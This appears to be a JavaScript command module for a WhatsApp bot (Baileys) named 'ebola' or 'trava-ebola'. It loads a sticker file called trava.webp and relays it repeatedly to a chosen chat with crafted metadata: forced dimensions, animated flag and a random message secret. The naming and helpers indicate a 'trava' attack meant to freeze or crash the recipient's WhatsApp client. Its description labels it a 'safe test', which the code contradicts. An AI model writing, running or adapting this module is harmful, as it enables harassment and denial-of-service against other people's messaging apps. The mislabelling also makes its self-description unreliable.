import { createHash, randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";
import { PREFIX } from "../../../config.js";
import { DangerError } from "../../../errors/index.js";
import { executarTrava, novoId, numero, sleep } from "../../../utils/travaLib.js";

let buffer = null;

function carregar() {
  if (buffer) return buffer;
  try {
    buffer = readFileSync(new URL("../../../../assets/stickers/trava.webp", import.meta.url));
  } catch {
    throw new DangerError("Falta assets/stickers/trava.webp.");
  }
  return buffer;
}

const mod = {
  slug: "ebola",
  nome: "ebola",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const dim = Math.min(numero(opts, "dim", 128), 512);
    const rep = Math.min(numero(opts, "rep", 1), 3);
    const payload = carregar();
    const up = await prepareWAMessageMedia(
      { sticker: payload },
      { upload: sock.waUploadToServer }
    );

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          messageContextInfo: { messageSecret: randomBytes(32) },
          stickerMessage: {
            ...up.stickerMessage,
            width: dim,
            height: dim,
            isAnimated: true,
            fileLength: payload.length,
            fileSha256: createHash("sha256").update(payload).digest(),
            stickerSentTs: Date.now(),
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "ebola",
  description: "Teste seguro de envio serializado de sticker.",
  commands: ["ebola", "trava-ebola"],
  usage: `${PREFIX}trava ebola --rep 3`,
  handle: (ctx) => executarTrava(ctx, mod),
};